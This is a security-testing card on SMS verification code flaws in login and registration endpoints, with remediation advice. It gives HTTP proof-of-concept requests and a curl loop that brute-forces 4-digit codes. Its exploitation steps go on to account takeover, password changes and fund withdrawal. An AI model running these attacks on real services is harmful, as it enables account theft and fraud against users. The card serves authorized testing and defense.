---
title: SMS Code Disclosure / Reuse / Brute Force (Arbitrary Account Takeover)
cve: None (business logic)
severity: critical
cvss: 9.1
product: In-house registration/login/password-change endpoints
versions: Any
ports: 80, 443
keywords: sms, code, code disclosure, reuse, brute force, takeover
entry: code in response / same code reused / 4-digit brute force
verified: false
sources: Compiled from public sources (business logic class, no CVE)
---

## Fingerprint

```
/api/sms/send      /api/user/register      /api/user/findpwd
/api/login (phone + code)   /api/user/bindPhone
```

Three classes of flaws, examined separately: **disclosure** (response body contains `code`/`smsCode`), **reuse** (same code valid for multiple phone numbers / multiple attempts), **brute force** (4 digits, no attempt limit, no expiry).

## Prerequisites

- A normally registered account; packet capture tool; authorized test phone numbers.

## PoC

```http
### A. Disclosure: send the code, inspect the response
POST /api/sms/send HTTP/1.1
Content-Type: application/json

{"phone":"13900000001","type":"login"}

# If the response contains {"code":"1234"} / a debug field / a msg with digits ⇒ log in directly

### B. Reuse: use the code received by phone A against phone B
POST /api/login HTTP/1.1
Content-Type: application/json

{"phone":"13900000002","code":"<code received by A>"}

### C. Brute force: 4 digits, no attempt limit
for c in $(seq -w 0000 9999); do
  r=$(curl -s -o /dev/null -w '%{http_code}' -X POST https://target/api/login -H 'content-type: application/json' -d "{\"phone\":\"13900000001\",\"code\":\"$c\"}")
  echo "$c $r"
done | grep -v ' 401'
```

## Exploitation Steps

1. Start with A: if the response contains the code, log in directly; many sites with "test environments left on" behave this way.
2. Then try B: check whether the code is bound only to the session and not to the phone number.
3. C: with 4 digits and no attempt limit, a hit is guaranteed within 10,000 attempts (throttle the rate, don't crash the service); 6 digits with no limit also works but is slower.
4. After taking over the account, check whether you can change the password / bind cards / withdraw funds (financial impact); on some sites, logging in lets you directly view other users' agent trees.
5. Evidence: one successful login request + response; do not leave behind a phone number list.

## Remediation and Mitigation

- Codes must only travel via the SMS channel; never return them in the response; 6 digits, 5-minute expiry, 5-attempt cap, single use.
- Strongly bind the code to session + phone number; persist failed-attempt counters to the database (in-memory counters can be bypassed by a restart).
- Apply unified rate limiting on login/password change/binding, across both phone number and IP dimensions.

## References

- OWASP Authentication Cheat Sheet; OWASP WSTG-ATHN-03.
